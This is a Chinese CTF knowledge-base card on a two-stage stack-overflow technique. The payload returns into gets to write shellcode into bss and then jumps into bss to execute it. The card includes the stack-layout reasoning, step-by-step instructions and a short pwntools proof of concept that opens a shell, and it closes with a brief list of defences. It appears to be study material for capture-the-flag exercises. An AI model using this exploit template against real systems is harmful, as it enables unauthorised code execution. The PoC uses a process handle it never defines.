---
id: ctf-pwn-ret2gets-bss-shellcode-two-stage
title: 栈溢出 → 返回到 gets(bss) 写入 shellcode → 再返回 bss 执行（ret2gets + bss shellcode 两段式，绕 NX/短溢出）
type: scenario
domain: ctf
path: ctf/pwn
technique: ret2gets-bss-shellcode-two-stage
tags:
- ctf
- pwn
- stack
- stack-overflow
- ret2gets
- bss
- shellcode
- i386
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:05+08:00'
  notes: 已对照原文 exp 核对 'a'*28+p32(gets)+p32(bss)+p32(bss) 两段式 payload 一致；删除了一处重复 wiki 引用；卡内无题名/平台名；dedup 仅命中自身；未实机复现
url: /docs/ctf/pwn/ctf-pwn-ret2gets-bss-shellcode-two-stage/
draft: false
kb_aliases:
- ret2gets bss shellcode
- gets 写 bss 再跳 bss
- 两段式 shellcode
- 栈溢出 bss 执行
---

## 一句话结论

栈溢出但只有一个「入口」可打时，把返回地址设成 `gets`、参数设成可写 bss、并把 gets 的返回地址也设成该 bss：`gets(bss)` 把 shellcode 读进 bss，gets 返回后直接跳进 bss 执行 shellcode（NX 不让执行栈、程序里又没有 system 时的通用两段式）。

## 原理

- 链布局（i386 cdecl）：`payload = 'a'*28 + p32(gets) + p32(bss) + p32(bss)`——第一个 `p32(gets)` 是 ret 目标；第二个 `p32(bss)` 是 gets 的返回地址（gets 返回后跳 bss）；第三个 `p32(bss)` 是 gets 的参数（写入目的地址）。
- 第一次 `sendline(payload)` 触发溢出；第二次 `sendline(asm(shellcraft.sh()))` 就是 gets 读入的 shellcode。
- bss 在 No PIE 下地址固定（`elf.bss()`）；NX 只管栈/堆，bss 若为可写不可执行会失败（本题 bss 可执行 / 或直接跳 shellcode 在 bss）。
- 优点：一次溢出用两个栈字（gets 地址 + 两次 bss）就把「写入 + 执行」串起来，不需要 libc 地址。

## 触发条件

- 栈溢出可控返回地址、可连续两次发送输入。
- 二进制导入 `gets`（或 `read`/`fgets` 配合作参数控制），No PIE，bss 可写可执行。
- 无 canary 或已泄露。

## 利用步骤

1. `elf.symbols['gets']`、`elf.bss()` 取地址。
2. 发 `b'a'*28 + p32(gets) + p32(bss) + p32(bss)`。
3. 发送 `asm(shellcraft.sh())`。
4. `interactive()`。

## PoC

```python
from pwn import *
elf = ELF("./chall")
gets = elf.symbols['gets']
bss = elf.bss()
payload = b'a' * 28 + p32(gets) + p32(bss) + p32(bss)
p.recvuntil(b"Give me your passcode: ")
p.sendline(payload)
p.sendline(asm(shellcraft.sh()))
p.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-stack-32bit-gets-ret2win-backdoor]]（gets 溢出 ret2win）；参考 [[ctf-pwn-shellcode-landing-jmp-rsp-repeat-padding-openat-sendfile]]（jmp rsp 落地）。
- 变体：用 `read(0, bss, n)` 需多一个 `pop;pop;pop` gadget；bss 不可执行时改为 ret2libc/mprotect。
- 边界：bss 非可执行（NX 覆盖）或 FULL RELRO 无关；有 PIE 需 leak。

## 检测与防御

- 防御：canary、PIE、把 bss 设为 NX（几乎所有现代默认）、禁用 gets。
